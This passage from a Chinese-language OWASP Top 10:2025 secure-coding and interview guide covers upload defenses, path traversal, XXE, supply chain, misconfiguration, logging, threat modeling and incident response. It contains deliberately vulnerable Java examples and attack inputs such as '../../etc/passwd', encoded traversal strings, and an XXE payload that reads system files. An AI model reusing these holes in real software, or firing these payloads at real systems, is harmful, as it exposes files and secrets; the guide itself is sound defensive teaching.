| 3. 存储与 Web 根隔离 | 存到非 Web 目录或对象存储私有桶；访问走受控下载接口 | 上传内容被当脚本执行、被爬虫/搜索引擎直接可达 | RCE 或信息泄露 |
| 4. 下载不回显执行 | 响应头 `Content-Disposition: attachment`、`X-Content-Type-Options: nosniff`、正确的 Content-Type | 「图马」在浏览器被当 HTML/JS 执行（存储型 XSS）、MIME 嗅探 | 存储型 XSS |

```java
// ✅ 防御写法：四道防线一次到位
private static final Set<String> ALLOWED_EXT = Set.of("png", "jpg", "jpeg", "pdf");
private static final Map<String, byte[]> MAGIC = Map.of(
        "png", new byte[]{(byte) 0x89, 'P', 'N', 'G'},
        "pdf", new byte[]{'%', 'P', 'D', 'F'});

@PostMapping("/upload")
public String upload(@RequestParam MultipartFile file) throws IOException {
    String ext = extension(file.getOriginalFilename());        // 白名单扩展名（防线 1）
    if (!ALLOWED_EXT.contains(ext)) throw new BadRequestException();
    if (!magicMatches(file.getInputStream(), MAGIC.get(ext))) throw new BadRequestException(); // 魔数（防线 1）

    String storedName = UUID.randomUUID() + "." + ext;         // 服务端命名（防线 2）
    Path target = STORAGE_DIR.resolve(storedName);             // 固定存储根 + 服务端名，与请求无关（防线 3）
    Files.copy(file.getInputStream(), target);
    fileStore.register(storedName, sanitizeName(file.getOriginalFilename())); // 原名只作展示
    return storedName;
}

// 下载：附件语义 + 禁嗅探（防线 4）
@GetMapping("/files/{id}")
public ResponseEntity<Resource> download(@PathVariable String id) {
    FileMeta meta = fileStore.get(id);                          // 存储名从库里查，不收路径
    return ResponseEntity.ok()
            .header(HttpHeaders.CONTENT_DISPOSITION, "attachment; filename=\"" + meta.displayName() + "\"")
            .header(HttpHeaders.X_CONTENT_TYPE_OPTIONS, "nosniff")
            .contentType(MediaType.parseMediaType(meta.contentType()))
            .body(new FileSystemResource(STORAGE_DIR.resolve(meta.storedName())));
}
```

**边界与代价**：魔数校验可被 polyglot 文件（合法图片头 + 附加代码）绕过，所以防线 1 只是第一道而非最后一道；最彻底的内容消毒是**图片重编码**（重新采样生成新图，剥离附加 payload），代价是丢失 EXIF 元数据、有 CPU 开销，适合图片场景不适合通用文件。防线 3 的对象存储版本：私有桶 + 短时效签名 URL，等价于「存储隔离 + 受控下载」。

### 4.2 路径穿越：canonical path 规范化

**结论**：路径穿越的本质是**「用户输入参与了文件路径且未规范化就使用」**——`../`、URL 编码、绝对路径都是形态，不是根因。防御的唯一正解：**先 resolve，再 normalize（必要时 toRealPath 解析符号链接），最后校验结果仍落在基目录内**；不能靠「过滤 `..` 字符串」。

**机制**：

```java
// ❌ 漏洞写法：用户输入直接参与路径
@GetMapping("/download")
public byte[] download(@RequestParam String name) throws IOException {
    return Files.readAllBytes(Paths.get(BASE_DIR + "/" + name));
    // name = ../../etc/passwd、%2e%2e%2f（WAF/解码层差异）、C:\Windows\...（Windows 环境）
}

// ✅ 防御写法：规范化 + 前缀校验
Path base = Paths.get(BASE_DIR).toRealPath();               // 解析符号链接后的真实基目录
Path target = base.resolve(name).normalize();               // 拼接 + 消解 ./ ../
if (!target.startsWith(base)) throw new SecurityException("path traversal");
// 文件可能存在时用 toRealPath() 校验更彻底（跟随最终真实路径）
return Files.readAllBytes(target);
```

| 攻击形态 | 示例 | 为什么黑名单难防 |
| --- | --- | --- |
| 相对穿越 | `../../etc/passwd` | 层级任意 |
| URL 编码 | `%2e%2e%2f`、双重编码 `%252e` | 框架解码次数与 WAF 不一致 |
| 绝对路径 | `/etc/passwd`（`resolve` 遇绝对路径直接替换基目录） | 看起来是「合法路径」 |
| 符号链接 | 指向基目录外的软链 | normalize 不解析链接，需 `toRealPath` |
| Zip Slip | 解压 zip 时 entry 名含 `../` | 载体是压缩包，形态最隐蔽 |

**边界与代价**：`normalize` 后 `startsWith` 校验是字符串级判断，符号链接场景要 `toRealPath`（代价：文件必须存在，且有一次磁盘 IO）；Windows 环境注意盘符与 `\`。Zip Slip 的校验点在解压循环里——**对每个 entry 单独做 normalize + 前缀校验**，与下载接口同理。实践上路径参与点要做全局盘点：下载、头像、模板加载、日志文件名、缓存 key 落盘，全部是同构风险。

---

## 5. XXE：XML 解析器的安全开关（2025 年归入 A02）

**结论**：XXE（XML External Entity，CWE-611）利用 XML 的 DTD 实体机制——解析器替你读取 `SYSTEM` 指向的任意 URI（本地文件、内网 HTTP），盲注场景还能外带数据；实体递归展开（Billion Laughs）则直接耗尽内存。2025 版 Top 10 把 CWE-611 与 CWE-776（实体展开）归入 **A02 Security Misconfiguration**——因为**防御就是改解析器配置，几个 feature 开关**。

**机制**：

```xml
<!-- 攻击者提交的 XML -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<order><id>&xxe;</id></order>       <!-- 解析后 id 元素内容变成 /etc/passwd 文件内容 -->
```

```java
// ❌ 漏洞写法：默认配置的 DocumentBuilderFactory（外部实体默认可用）
DocumentBuilder db = DocumentBuilderFactory.newInstance().newDocumentBuilder();
Document doc = db.parse(userXml);

// ✅ 防御写法：禁 DTD 是最彻底开关；兼容不了再逐项禁外部实体
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);       // 禁 DTD（连实体展开一并解决）
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);     // 禁一般外部实体
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);   // 禁参数实体（Blind XXE 载体）
dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
DocumentBuilder db = dbf.newDocumentBuilder();
```

| 场景 | 利用形态 | 归属 |
| --- | --- | --- |
| 读本地文件 | `file:///etc/passwd`、`file:///proc/self/environ`（泄密钥） | CWE-611 |
| 内网探测/SSRF 面 | `http://内网地址/`、`gopher`（取决于库） | 与 A01 SSRF 的交叉 |
| Blind XXE | 参数实体 + 外带通道（把数据发到攻击者服务器） | CWE-611 |
| Billion Laughs | 递归实体展开，指数级膨胀耗内存 | CWE-776 |

**边界与代价**：`disallow-doctype-decl` 会**拒绝一切带 DTD 的合法 XML**——第三方规范文档（带 `<!DOCTYPE>`）会解析失败，需要业务评估；退路是逐项禁外部实体 + 限制展开次数。一个高频工程坑：**`DocumentBuilderFactory`/`SAXParserFactory` 实例与解析器都不是线程安全的**，不要做成单例共享——安全配置要随实例创建，天然要求每次（或 ThreadLocal）新建。最后，解析器的安全默认值一直在演进（如新版本 XML 库收紧），升级依赖时回归测试解析行为。

---

## 6. 供应链安全（A03）：从「组件有洞」到「管道被投毒」

### 6.1 概念扩展：2021 与 2025 的口径差

**结论**：2025 版把 A06:2021「易受攻击和过时的组件」扩展为 A03「软件供应链失效」，范围从**「你的依赖有已知漏洞」**扩展到**「依赖、构建系统、分发基础设施整个生态被危害」**。前者是「已知坏」（能靠版本比对发现），后者是「未知的坏」（包是「合法」的，里面是恶意代码）——两者的检测与防御逻辑完全不同。

| 维度 | 易受攻击组件（2021 口径） | 供应链失效（2025 口径） |
| --- | --- | --- |
| 发生了什么 | 依赖里存在已知漏洞 CVE | 有人把恶意内容放进链条（依赖/构建/分发） |
| 怎么发现 | 版本比对漏洞库（SCA 扫描） | 极难——包本身是「正版」，无漏洞编号 |
| 怎么防 | 升级、打补丁 | 锁定与校验、来源可信、最小权限构建 |
| 典型事件 | Struts2、Log4Shell | SolarWinds、xz-utils、恶意 npm 包 |

### 6.2 攻击面分类与典型案例

| 攻击面 | 形态 | 典型案例 |
| --- | --- | --- |
| 依赖投毒 | 攻击者直接发布恶意包 | npm 生态历年恶意包潮；维护者账号被钓鱼接管后发布恶意版本 |
| typosquatting | 抢注与热门包「长得像」的名字，等开发者手滑安装 | `react-native` vs 抢注变体等（各语言 registry 均有案例） |
| 依赖混淆 | 私有包名与公共 registry 撞名，包管理器优先拉公共侧的高版本 | 2021 年依赖混淆系列披露（多家大厂中招） |
| 维护者弃坑/易手 | 被弃维护的包移交后植入恶意代码 | event-stream（2018，popular 包易手后加恶意逻辑） |
| 构建系统投毒 | 攻破构建流水线，让官方构建产物带毒 | SolarWinds SUNBURST（2020，更新服务器分发带后门的官方签名更新） |
| 更新通道/上游投毒 | 在上游开源库中植入条件触发的后门 | xz-utils 后门（CVE-2024-3094，2024，长期潜伏维护者身份+构建脚本注入，影响 sshd 链路） |
| protestware/断供 | 维护者主动破坏（供应链的「非恶意」面） | colors.js/faker.js（2022） |
| 组件漏洞的链式放大 | 一个基础组件漏洞 × 万亿下游引用 | Log4Shell（CVE-2021-44228，2021 年底，`${jndi:}` lookup → 全行业应急） |

**边界与代价**：注意区分——Log4Shell 根因是组件自身的 JNDI 注入缺陷（2021 口径的 A06），但它演示了供应链的结构性风险：**一个你从未读过源码的传递依赖，能在数小时内让全世界的应用同时告急**。2025 口径的 A03 关注的是前两类「恶意注入」事件的共性：它们都不产生「可扫描的已知漏洞」，防御重心从「打补丁」转向「控制谁能进入链条」。

### 6.3 防御体系：锁定、校验、SBOM、扫描、CI/CD

**结论**：供应链防御是一套组合拳，按「事前锁定 → 事中校验 → 事后可追溯」组织，没有单点银弹。

**第一层：锁定与校验（事前）**

| 措施 | 生态实现 | 防什么 |
| --- | --- | --- |
| 锁文件 + 提交仓库 | `package-lock.json`（含 integrity 哈希）、Maven/Gradle 锁定插件 | 版本漂移、传递依赖被换 |
| 哈希校验模式 | npm integrity 字段、pip `--require-hashes`、Gradle dependency verification | registry 内容被替换 |
| 私有代理仓库 | Nexus/Artifactory 作为唯一出站源 + 出站网络限制 | typosquatting、依赖混淆（私有名不落到公共侧） |
| 新依赖准入 | 引入时长/维护活跃度/下载量评审，同名相似包人工确认 | 投毒包、弃坑包 |

**第二层：SBOM（事后可追溯）**

**结论**：SBOM（Software Bill of Materials，软件物料清单）是「你的应用由哪些组件构成」的机器可读清单。它的价值不在「生成」，而在**新漏洞爆发时能立刻回答「我受不受影响」**——没有 SBOM，Log4Shell 那种全行业应急就是全仓库 grep 猜谜。

| 格式 | 出身 | 适用 |
| --- | --- | --- |
| CycloneDX | OWASP 出品，安全场景导向 | 漏洞关联、安全合规场景 |
| SPDX | Linux 基金会，许可合规出身 | 许可证合规、政府/采购场景 |

**第三层：扫描工具（持续）**

| 工具 | 生态 | 定位 |
| --- | --- | --- |
| OWASP Dependency-Check | Maven/Gradle 等 JVM 生态 | 对接 NVD/CPE 的告警式 SCA，OWASP 官方工具 |
| `npm/pnpm audit` | npm | 对接 registry advisory 数据库，随包管理器内置 |
| `pip-audit` | PyPI | 对接 PyPI advisory database |
| Trivy/Snyk 类商业/开源扫描器 | 多生态 | 镜像 + 依赖 + IaC 一体化（选型需按告警噪音评估） |

**边界与代价**：扫描器的通病是**告警噪音**——大量「有 CVE 但不可达」的报警会让团队麻木，最终忽略真问题。工程化解法：扫描进入 CI 但按严重度+可达性分级出块（阻断 vs 报表），SBOM + 漏洞库联动做「受影响面」裁剪。

**第四层：CI/CD 与构建环境（交叉 A08/A02）**

- **最小权限**：CI token 只授予当前流水线所需权限；发布凭据不用长期静态密钥，用短时效凭据/OIDC 换取。
- **可复现构建与来源证明**：provenance/签名（SLSA 框架给了分级标准）让「这个制品确实由我们的流水线从这些源码构建」可验证。
- **构建环境隔离**：流水线跑在一次性环境；受保护分支与发布通道单独管控——SolarWinds 的教训就是构建机器成了最脆弱的一环。
- **AI 供应链交叉**：AI 生成的代码引入幻觉包名（依赖投毒的新入口）、prompt 注入进 CI 助手等，见 [AI Coding 安全与治理](../ai-coding/security-and-governance.md)——AI 不改变供应链原则，只增加了「代码来源」这一层的不可信面。

**追问：锁文件提交了就安全吗？** 锁文件解决「版本不被漂移」，但 2025 口径的攻击（恶意包首发、构建投毒）发生在「锁定的正是恶意版本」——所以锁 + 哈希 + 来源可信 + 准入评审是四件事不是一件。面试里能说出「锁定防漂移、校验防替换、准入防投毒」这个分工就是完整答案。

---

## 7. 安全配置错误（A02）：一张可落地的工程清单

### 7.1 服务端配置错误清单

**结论**：A02 在 2025 版升到第 2 名（3.00% 受测应用命中），原因是「应用行为越来越多地交给配置驱动」。它是最不需要高深技术的一类风险——**每一项都是「检查一下就能修」**，所以工程化程度极高。下表按 Spring Boot 生态给可落地清单（版本：OWASP Top 10:2025 A02 映射范围 + Spring Boot 2.x/3.x 实践）：

| 风险点 | 典型样子 | 防御落地 |
| --- | --- | --- |
| Actuator 端点裸暴露 | `management.endpoints.web.exposure.include=*`，`/actuator/env`、`/actuator/heapdump` 匿名可访问（拉配置与内存快照） | 默认只暴露 `health`、`info`（Boot 2.x 起的默认；Boot 1.x 曾默认全量）；生产显式 `exclude` 敏感端点 + Spring Security 保护 + management 独立端口/内网 |
| 默认凭据 | admin/admin、H2 console 默认开启、Druid 监控页弱口令 | 首次启动强制改密；镜像/配置扫描纳入 CI；用不到的组件直接禁用 |
| debug 痕迹 | devtools 进了生产包、Swagger/Knife4j 生产暴露、Struts `devMode=true` | prod profile 排除调试组件；文档接口按环境开关；框架 `devMode` 类开关扫描 |
| 错误响应泄栈 | 500 页面回显堆栈与 SQL 片段 | 统一异常处理器对外只给 traceId；`server.error.include-stacktrace=never`；Boot 2.3 起 `include-message` 默认不再回显异常 message（升级时确认旧配置残留） |
| 目录列举 | Tomcat `listings=true` 或默认页含示例应用 | 关闭 listing；删除容器示例应用与默认页 |
| CORS 全开 | `Access-Control-Allow-Origin: *` 且 `allowCredentials=true` | 按域白名单；细节与响应头体系见 [CORS 与 Web 网络安全](../network/cors-and-web-network-security.md) |
| 旧框架默认值 | JMX 远程开启、RMI 注册表、老版本组件的示例端点 | 基线加固清单（CIS Benchmark 类）+ 启动扫描 |
| 密钥进配置 | 数据库密码明文在 application.yml、密钥硬编码 | 环境变量/外部密管（Vault/KMS）；A02 官方防御原话即「用身份联邦、短时效凭据或平台 RBAC，不要把静态密钥嵌进代码、配置文件或流水线」 |

**机制**：A02 的官方「易受攻击情形」清单里有一条最值得写进流程：「缺少可重复的加固流程」。工程转化是——**配置基线代码化**（同一套加固配置用于 dev/QA/prod，凭据不同），配合启动时自动校验（配置审计工具或自研 checker），让「漏配」在部署期暴露而不是被渗透测试发现。

### 7.2 错误处理与 fail-open（A10 交叉）

**结论**：2025 新增的 A10「异常条件处理不当」（24 个 CWE）关注「系统在异常路径上的行为」：错误信息过度暴露、fail-open（异常时放行）、资源耗尽。它和 A02 的「错误响应泄栈」互为表里——A02 管配置，A10 管代码路径。

| 异常路径行为 | 风险 | 正确姿势 |
| --- | --- | --- |
| 错误响应泄栈/内部信息 | 给攻击者提供 SQL、框架版本、路径结构 | 统一异常处理器；对外仅 traceId + 通用文案；详情进日志（配合第 8 节） |
| fail-open | 鉴权服务超时 → 默认放行 | 安全开关默认 fail-closed；可用性用降级预案解决，不用「放行」解决 |
| catch 吞异常 | 异常被静默吞掉，系统带病运行 | 记录 + 告警；安全相关异常（鉴权失败、校验失败）必须可观测 |
| 资源无上限 | 解压炸弹、超大文件、无限循环 | 尺寸/次数/时限上限（与上传、XML 解析、反序列化入口都相关） |

**边界与代价**：fail-closed 的代价是可用性——下游抖动会放大成拒绝服务。取舍原则：**鉴权与数据完整性 fail-closed，功能性依赖可降级**。这是 A10 与可用性设计的交界，也呼应第 9 节威胁建模里 DoS 的控制。

---

## 8. A09 与安全运营：日志、告警与响应闭环

### 8.1 该记什么，不该记什么

**结论**：A09 的 2025 更名（Monitoring → Alerting）点破了这类失效的本质——**日志的价值终点是「触发正确的行动」**，没有告警的高质量日志只是磁盘成本。工程上的两个清单：

| 该记（认证与授权事件为纲） | 不该记 |
| --- | --- |
| 认证成功/失败（用户标识、来源 IP、时间） | 密码明文/密码哈希 |
| 授权失败/权限拒绝（403、越权尝试） | session/token 全量（至少脱敏：只记指纹/前几位） |
| 输入校验失败、注入特征请求 | 身份证号、银行卡、手机号明文（脱敏后可记） |
| 高频异常、业务阈值突破 | 大体量 dump（日志本身成为 DoS 面/泄露面） |
| 管理操作与配置变更 | — |

**机制**：为什么 A09 的 CWE 只有 5 个却常驻榜单？因为它是「**检测-响应**」的地基：第 3 节反序列化、第 7 节配置错误若被利用，攻击全程的痕迹都在日志里——日志缺失意味着攻击者可以无限期潜伏。记录侧的工程要点：结构化格式（JSON 字段，见 2.7）、不可篡改存储（关键审计流写 WORM/远端）、时间戳统一（跨系统对时间线的前提）。

### 8.2 从日志到响应的闭环

**结论**：告警闭环 = 日志 → 聚合 → 规则/基线告警 → 响应动作 → 复盘改进。缺任何一环，A09 就「失效」。

```mermaid
flowchart LR
    L["结构化日志<br/>（认证/授权/校验失败）"] --> P["日志聚合平台<br/>（统一时间戳/字段）"]
    P --> A["告警规则<br/>（多次失败、异常 IP、突增流量）"]
    A --> R["响应动作<br/>（封禁 IP/账号、隔离实例、轮换密钥）"]
    R --> I["复盘改进<br/>（补日志盲区、加规则）"]
    I --> L
```

| 环节 | 常见失效 | 落地标准 |
| --- | --- | --- |
| 记录 | 字段不结构化、时间不一致 | JSON 字段 + UTC 统一 + traceId 串联 |
| 聚合 | 日志分散在各实例，无人看 | 集中平台；保留期满足审计要求 |
| 告警 | 有日志无规则，或有规则无人响应 | 安全事件分级 + 明确的值班响应动作 |
| 响应 | 告警邮箱无人看 | 告警必须挂到可执行动作（runbook），而不是纯通知 |
| 复盘 | 事件过后不改进 | 每次真实告警回看：该记的记了吗？规则该加吗？ |

---

## 9. 威胁建模入门（A06）：STRIDE 与三个问题

**结论**：A06 Insecure Design 的官方定位是「实现再正确也救不了的设计缺陷」——它只能靠**设计期的威胁建模**发现。入门只需掌握一套分类（STRIDE）和三个问题（资产/入口/信任边界）。

**机制一：STRIDE 六类对照表**（每类一句话 + 典型控制 + 对应 Top 10）：

| 威胁 | 一句话 | 典型控制 | 对应 Top 10:2025 |
| --- | --- | --- | --- |
| Spoofing（仿冒） | 冒充他人身份 | 强认证、MFA、凭据保护 | A07 |
| Tampering（篡改） | 中途改数据/代码 | 签名、完整性校验、TLS | A08 |
| Repudiation（抵赖） | 干了不认账 | 审计日志 + 防篡改存储 | A09 |
| Information Disclosure（信息泄露） | 不该看的看见了 | 加密、最小暴露面 | A04 |
| Denial of Service（拒绝服务） | 把资源耗尽 | 限流、冗余、配额 | A02/A10 交界 |
| Elevation of Privilege（提权） | 越到更高权限 | 服务端授权、最小权限 | A01 |

**机制二：三个问题**（一次 30 分钟的白板建模）：

1. **资产是什么？**——哪些数据/能力丢了最疼（用户数据、支付能力、签名密钥）。
2. **入口有哪些？**——不可信输入能从哪里进来（HTTP、MQ、文件、第三方回调、AI 管道）。
3. **信任边界在哪？**——数据从「不可信」到「可信」的每一次跨界（浏览器→BFF、公网→内网、用户→管理员），每个边界至少问一句「跨界时验证了什么」。

**边界与代价**：什么时候值得正式做威胁建模？——新系统设计期、重大架构变更、接入不可信第三方（开放 API、AI 能力）、处理敏感数据（金融/医疗）；日常迭代用轻量版（三个问题 + STRIDE 对照过一遍变更点）。全面建模的成本很高（会议 + 文档 + 跟踪），对大多数业务系统，**「每个信任边界一句『这里验证了什么』」的纪律**比完整的正式流程更有性价比。

---

## 10. 事件排查：从「可能被入侵」信号到最小权限收尾

**结论**：拿到「可能被入侵」信号（WAF 拦截记录、异常流量、蜜罐命中、外部漏洞报告、账号异常登录）时的第一原则是**先止损再排查**——很多团队本能地先删日志/重启机器，恰好破坏证据并触发攻击者的持久化动作。

```mermaid
flowchart TD
    S["信号：WAF 告警 / 异常流量 / 外部报告"] --> A["止损与保全<br/>封禁入口、隔离实例（保留镜像与日志）、保留证据"]
    A --> T["时间线还原<br/>访问日志 → 应用日志 → 审计日志，找首次异常与影响面"]
    T --> E["入口定位<br/>哪个入口、哪类漏洞（对照 Top 10 分类）"]
    E --> L["横向移动面排查<br/>凭证泄露面、内网服务可达性、信任关系（SSO/密钥/CI 凭据）"]
    L --> F["收尾：最小权限盘点<br/>轮换全部相关凭据、收敛权限、补日志盲区与告警规则"]
```

| 步骤 | 关键动作 | 常见错误 |
| --- | --- | --- |
| 止损 | 封 IP/账号、下线受影响实例（镜像保留） | 直接销毁实例丢证据 |
| 时间线 | 按时间串访问日志/应用日志/审计日志 | 只看单点日志，串不起因果 |
| 入口定位 | 定位漏洞类别（对照第 1.3 节地图），评估同类入口 | 只修单点，同类问题散落各处 |
| 横向移动 | 盘点泄露凭证的权限范围：数据库账号、内网服务、云 API、CI/CD 凭据 | 假设「就在 Web 层」，漏掉凭证横向 |
| 收尾 | **最小权限原则收尾**：轮换密钥、权限收敛、补日志告警盲区 | 只删后门不改权限，攻击者用原凭据回来 |

**边界与代价**：排查的价值一半在「这次」，另一半在「下次」——每一次真实事件都应该回到第 8 节的闭环：日志盲区补上、告警规则补上、同类入口在代码层修掉。最小权限是整个体系的终点站：入侵的损害上限，基本等于「被打进的账号有多大权限」。

---

## 11. 高频追问集

**Q1：OWASP Top 10 是漏洞清单还是风险清单？2025 版最大的变化是什么？**
期望答案：风险类别清单（背后映射 CWE），基于 280 万应用数据 + 社区问卷排出的共识排名。2025 版（第 8 版）三个变化：SSRF 并入 A01（访问控制边界问题）、A06:2021 组件漏洞扩展为 A03 供应链失效（全链条）、新增 A10 异常条件处理；A07/A09 更名，A09 从 Monitoring 改 Alerting 强调「日志要触发行动」。

**Q2：SSRF 为什么并入 A01，XXE 为什么归 A02？**
期望答案：SSRF 本质是服务端替攻击者向不可达目标发请求——是信任边界/访问控制问题，所以并入 A01；XXE 的防御是解析器配置开关（禁 DTD/外部实体），属于配置范畴，所以 CWE-611/CWE-776 归入 A02（2025 版映射）。能答出「归类的依据是根因」说明读过方法论。

**Q3：注入防御的第一原则？为什么黑名单不够？**
期望答案：数据与指令分离（参数化/结构化 API），黑名单是纵深补充不是第一防御——解释器语法灵活、转义易错，官方原话称这类缓解 error-prone 且不稳健。

**Q4：命令注入里「sh -c + 参数数组」为什么是伪防御？**
期望答案：`-c` 的参数会被 shell 当脚本完整解析，数组只是表象；判据是「有没有解释器拿到完整语句」。正确写法是 `ProcessBuilder("cmd", arg1, ...)` 不进 shell，且注意目标程序自身的参数语义（`--` 选项、`@file`）。

**Q5：Java 原生反序列化 RCE 的原理一句话？**
期望答案：`readObject` 恢复对象时自动执行 `readObject`/`readResolve` 等回调，classpath 上的 gadget 链（如 commons-collections Transformer 链）把这些回调反射串联到 `Runtime.exec`——反序列化是入口，杀伤力来自依赖。防御：跨信任边界禁用原生序列化，必须用时 JEP 290 `ObjectInputFilter` 白名单。

**Q6：fastjson autoType 事件的时间线口径？**
期望答案：≤1.2.24 默认可用 → 1.2.25 黑名单 + autoTypeSupport 默认关 → 多轮黑名单绕过 → 1.2.68 引入 safeMode（根治开关）→ 2022 fastjson2 默认不启用 autoType。教训：黑名单在「可指定任意类」模型下注定失败；事故常出在「业务显式打开开关」而不是版本旧。

**Q7：上传四道防线各防什么？缺一道会怎样？**
期望答案：①白名单+魔数防伪装落盘；②重命名防穿越覆盖与同名污染；③存储与 Web 根隔离防被执行；④附件响应头防浏览器执行。缺 ①WebShell 落盘、缺②覆盖任意文件、缺③RCE、缺④存储型 XSS——四道彼此独立，缺一不可。

**Q8：路径穿越为什么必须 canonical path 校验，过滤 `..` 不行？**
期望答案：URL 编码/双重编码/绝对路径/符号链接都是变形；`normalize` + `startsWith(base)`（必要时 `toRealPath`）在「语义层」校验落点，而字符串过滤防不住编码歧义与解码次数差异。Zip Slip 是同构问题（解压 entry 校验）。

**Q9：SBOM 是什么？CycloneDX 和 SPDX 怎么选？**
期望答案：软件物料清单（机器可读的组件构成清单），核心价值是新漏洞爆发时立刻回答「我受不受影响」。CycloneDX 出自 OWASP、偏安全场景；SPDX 出自 Linux 基金会、偏许可合规。锁定防漂移、校验防替换、准入防投毒、SBOM 防盲修——四件事不能互相替代。

**Q10：A09 从 Monitoring 改成 Alerting 说明什么？日志该记/不该记什么？**
期望答案：没有告警的高质量日志对识别事件几乎无价值——日志的价值终点是触发行动。该记：认证成败、授权拒绝、输入校验失败、管理操作；不该记：密码明文/哈希、token 全量、敏感个人信息明文（脱敏后可记）。

**Q11：STRIDE 每类对应什么控制？什么时候值得正式做威胁建模？**
期望答案：Spoofing→认证；Tampering→完整性；Repudiation→审计；Info Disclosure→加密/最小暴露；DoS→限流冗余；EoP→授权/最小权限。正式建模留给新系统设计期、重大架构变更、不可信第三方接入、敏感数据场景；日常用「三个问题（资产/入口/信任边界）+ 每个边界问『验证了什么』」的轻量版。

**Q12：拿到「可能被入侵」信号，第一步做什么？**
期望答案：先止损（封禁/隔离但保留镜像与日志）再排查；按访问日志→应用日志→审计日志还原时间线，定位入口并对照 Top 10 找同类问题，重点排查凭证泄露的横向移动面，最后以最小权限收尾（轮换密钥、权限收敛、补日志与告警盲区）。

---

## 12. 参考资料

- OWASP Top 10:2025 官方发布页：<https://owasp.org/Top10/2025/>（引言/方法论：<https://top10.owasp.org/2025/0x00_2025-Introduction>；A02 页含 CWE-611 映射清单；A05 页含注入定义与防御原则）
- OWASP Top 10 项目主页（版本状态）：<https://owasp.org/projects/top-ten/>
- OWASP Cheat Sheet 系列：Injection Prevention / SQL Injection Prevention / XML External Entity Prevention / Deserialization / File Upload / Unvalidated Redirects：<https://cheatsheetseries.owasp.org/>
- OWASP ASVS（应用安全验证标准）：<https://owasp.org/www-project-application-security-verification-standard/>
- OWASP Proactive Controls（C3 Secure Database Access 等）：<https://owasp.org/www-project-proactive-controls/>
- OWASP Dependency-Check：<https://owasp.org/www-project-dependency-check/>
- SBOM 标准：CycloneDX <https://cyclonedx.org/>、SPDX <https://spdx.dev/>
- SLSA（Supply-chain Levels for Software Artifacts）：<https://slsa.dev/>
- JDK 序列化过滤：JEP 290（Serial Object Filtering）、JEP 415（JEP 290 扩展至 RMI），JDK 官方文档
- Jackson PolymorphicTypeValidator 官方文档（jackson-databind GitHub）
- 典型供应链事件：Log4Shell（CVE-2021-44228）、xz-utils 后门（CVE-2024-3094）、SolarWinds SUNBURST（2020）、event-stream（2018）、依赖混淆披露（2021）
- 本库专题：[访问控制与 RBAC](access-control-and-rbac.md)、[密码与凭据存储](password-and-credential-storage.md)、[密码学实践与坑](crypto-practice-and-pitfalls.md)、[认证基础与会话](auth-basics-and-session.md)、[JWT 深入](jwt-deep-dive.md)、[OAuth2 与 OIDC](oauth2-and-oidc.md)、[SSO 与身份联邦](sso-and-identity-federation.md)、[Spring Security 实践](spring-security-practice.md)、[API 安全设计](api-security-design.md)、[MyBatis 动态 SQL 与注入](../backend/java/mybatis/dynamic-sql-and-injection.md)、[HTML 与前端安全](../frontend/html/html-and-security.md)、[CORS 与 Web 网络安全](../network/cors-and-web-network-security.md)、[AI Coding 安全与治理](../ai-coding/security-and-governance.md)

---

## 附：一页速记

**Top 10 怎么读**
1. Top 10 是「数据参考 + 社区问卷」的风险类别排名（280 万应用、589→248 个 CWE），不是漏洞清单；工具永远测不全（A01/A06 靠人工）。
2. 2025 版（第 8 版）：SSRF 并入 A01；A06:2021 扩展成 A03 供应链（数据最少、CVE 利用/影响分最高、问卷第一）；新增 A10 异常条件；A07/A09 更名——A09 强调「日志要触发告警行动」。
3. 全景地图：A01→访问控制专题；A04→密码学专题；A07→认证/密码专题；A05 注入家族、A02 服务端清单、A03 供应链、A08 反序列化、A09 运营、A06 建模→本篇。

**注入家族**
4. 共同根因「数据当代码进了解释器」；第一防御「数据与指令分离」，黑名单只是纵深。
5. SQL→MyBatis 专题（`#{}` 预编译）；XSS→HTML 专题；命令注入→参数数组不进 shell（`sh -c + 数组`是伪防御）；SpEL→`SimpleEvaluationContext`；NoSQL→类型安全构造器 + 禁 `$where`；SSTI→模板固定数据传参（`SAFER_RESOLVER` 只是兜底）；日志→清洗 CR/LF + 结构化。

**反序列化与文件**
6. 原生反序列化 RCE：readObject 自动执行恢复钩子，classpath gadget 链反射到 exec；防御优先级：跨信任边界禁用 > ObjectInputFilter 白名单 > 依赖治理 > 隔离。
7. fastjson autoType：黑名单-绕过循环数年，1.2.68 safeMode 是根治开关，迁移 fastjson2；Jackson 用 `activateDefaultTyping + BasicPolymorphicTypeValidator` 白名单，`LaissezFaire` 等于没防。
8. 上传四道防线（白名单+魔数 / 重命名 / 存储隔离 / 附件响应头）各自独立缺一不可；路径穿越唯一正解 resolve+normalize+`startsWith` 基目录（符号链接用 `toRealPath`），Zip Slip 同构。

**XXE 与配置**
9. XXE（2025 归 A02）：`disallow-doctype-decl` 是最彻底开关，逐项禁外部实体是退路；`DocumentBuilderFactory` 非线程安全，别做单例。
10. A02 清单：Actuator 默认只 health/info（1.x 曾全量）、默认凭据、debug 痕迹、错误响应不泄栈（Boot 2.3+ 连 message 都不回显）、关目录列举、CORS 白名单、密钥进密管。
11. A10 与 A02 交界：安全开关 fail-closed、功能性依赖可降级；异常路径要有上限（解压炸弹/超大文件）。

**供应链与运营**
12. A03 口径扩展：锁定防漂移、哈希校验防替换、私有仓库+准入防投毒、SBOM（CycloneDX 安全向/SPDX 合规向）防盲修、CI/CD 最小权限+短时凭据+provenance；AI 供应链见 AI 专题。
13. A09 闭环：结构化日志 → 聚合 → 分级告警挂 runbook → 复盘补盲区；认证事件/权限拒绝/校验失败要记，密码、token 全量、敏感明文不记。
14. 威胁建模：STRIDE 六类各自配控制（认证/完整性/审计/加密/限流/授权）；三问资产-入口-信任边界；正式建模留给新系统与大变更。
15. 事件响应：先止损保证据 → 时间线 → 入口归类 → 横向移动面（凭证！）→ 最小权限收尾；入侵损害上限 ≈ 被打进账号的权限上限。

**一句话**
> 安全不是多加一个过滤器，而是守住每一条「数据变代码」的通道和每一层「信任跨界」的边界——Top 10 给你地图，专题给你工事，最小权限决定你被打穿时的损害上限。
